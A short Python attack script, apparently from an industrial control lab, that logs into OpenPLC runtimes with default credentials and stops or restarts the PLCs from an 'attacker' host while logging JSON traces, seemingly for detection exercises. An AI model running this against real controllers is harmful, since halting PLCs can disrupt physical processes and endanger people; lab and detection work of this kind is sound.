#!/usr/bin/env python3
"""Stop / resume of the OpenPLC runtime FROM THE ATTACKER CONTAINER.

Same command as the authorized EWS tool (OpenPLC web interface), sent from an unauthorized host.
"""
from __future__ import annotations

import argparse
import json
import os
import re
import sys
import time
from datetime import datetime, timezone

import requests

PLC_IP = {"plc1": "172.30.20.11", "plc2": "172.30.20.12", "plc3": "172.30.20.13"}


def trace(**kw) -> None:
    kw = {"ts": datetime.now(timezone.utc).isoformat(timespec="milliseconds")
          .replace("+00:00", "Z"), "poste": "atk", **kw}
    print(json.dumps(kw, ensure_ascii=False), flush=True)


def main() -> None:
    a = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    a.add_argument("cmd", choices=["arreter", "demarrer"])
    a.add_argument("plc", choices=PLC_IP)
    o = a.parse_args()
    base = f"http://{PLC_IP[o.plc]}:8080"
    s = requests.Session()
    r = s.post(f"{base}/login", timeout=10, data={
        "username": os.environ.get("OPENPLC_USER", "openplc"),
        "password": os.environ.get("OPENPLC_PASSWORD", "openplc")})
    if "logout" not in r.text and "dashboard" not in r.url:
        trace(action="login", cible=o.plc, resultat="echec")
        sys.exit(3)
    s.get(f"{base}/{'stop_plc' if o.cmd == 'arreter' else 'start_plc'}", timeout=30)
    time.sleep(1)
    m = re.search(r"Status: <i>(\w+)</i>", s.get(f"{base}/dashboard", timeout=30).text)
    trace(action=o.cmd, cible=o.plc, ticket=None, source="hote_non_autorise",
          status=m.group(1) if m else "inconnu")


if __name__ == "__main__":
    main()
